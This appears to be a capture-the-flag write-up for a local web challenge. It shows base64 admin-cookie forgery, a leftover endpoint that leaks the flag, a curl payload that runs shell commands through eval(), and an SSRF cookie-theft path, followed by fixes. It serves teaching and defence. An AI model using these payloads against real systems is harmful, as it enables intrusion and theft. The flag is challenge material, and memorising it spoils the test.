# Write-up — 05 · Eval RCE

**Category:** Web — Forged cookie / SSRF / RCE
**Flag:** `CLOG{1_w4s_w4it1nG_4_U_:)}`

## Recon

The landing page is a login form. The server sets a cookie:

```
initialCookie = aXNBZG1pbj1mYWxzZQ
```

In base64 this decodes to `isAdmin=false`.

## Step 1 — Forge the admin cookie

The middleware only decodes the cookie and compares it to `isAdmin=true`:

```js
const decodedCookie = Buffer.from(req.cookies.initialCookie, 'base64').toString();
if (decodedCookie === 'isAdmin=true') req.isAdmin = true;
```

So just replace the cookie with the base64 of `isAdmin=true`:

```
initialCookie = aXNBZG1pbj10cnVl
```

You then reach `/adminPanel`.

> Alternative: logging in as `admin` / `6c8ec5a630d38b8cd1873b38e6512c14` sets
> the `isAdmin=true` cookie directly.

## Step 2 — Retrieve the flag

The `/ToBeDeleted!` endpoint was left in production. On **GET** it returns the
"admin credentials", whose `surname` field holds the flag:

```bash
curl http://localhost:3000/ToBeDeleted!
# {"name":"admin","surname":"CLOG{1_w4s_w4it1nG_4_U_:)}","age":30,"job":"admin"}
```

**Flag:** `CLOG{1_w4s_w4it1nG_4_U_:)}`

## Extra vectors (bonus)

The challenge contains two other intentional vulnerabilities:

- **RCE via `eval`**: `POST /execute-js` passes the `jsCode` field straight to
  `eval()`, giving full server-side code execution.

  ```bash
  curl -X POST http://localhost:3000/execute-js \
       -d "jsCode=require('child_process').execSync('id').toString()"
  ```

- **SSRF via Puppeteer**: `POST /capture-screenshot` launches a headless browser
  that visits the supplied URL **with** the secret `SuperSecretCookie`. Pointing
  the URL at an attacker-controlled endpoint exfiltrates that cookie, which then
  unlocks `/sandbox`.

## Fixes

- Never derive a role from an unsigned cookie. Use a server-side session or a
  signed, verified JWT.
- Remove `/ToBeDeleted!` and `/execute-js`. `eval()` on user input is a direct RCE.
- Restrict the URLs accepted by `/capture-screenshot` (allowlist, block internal
  addresses) and do not inject a secret into it.
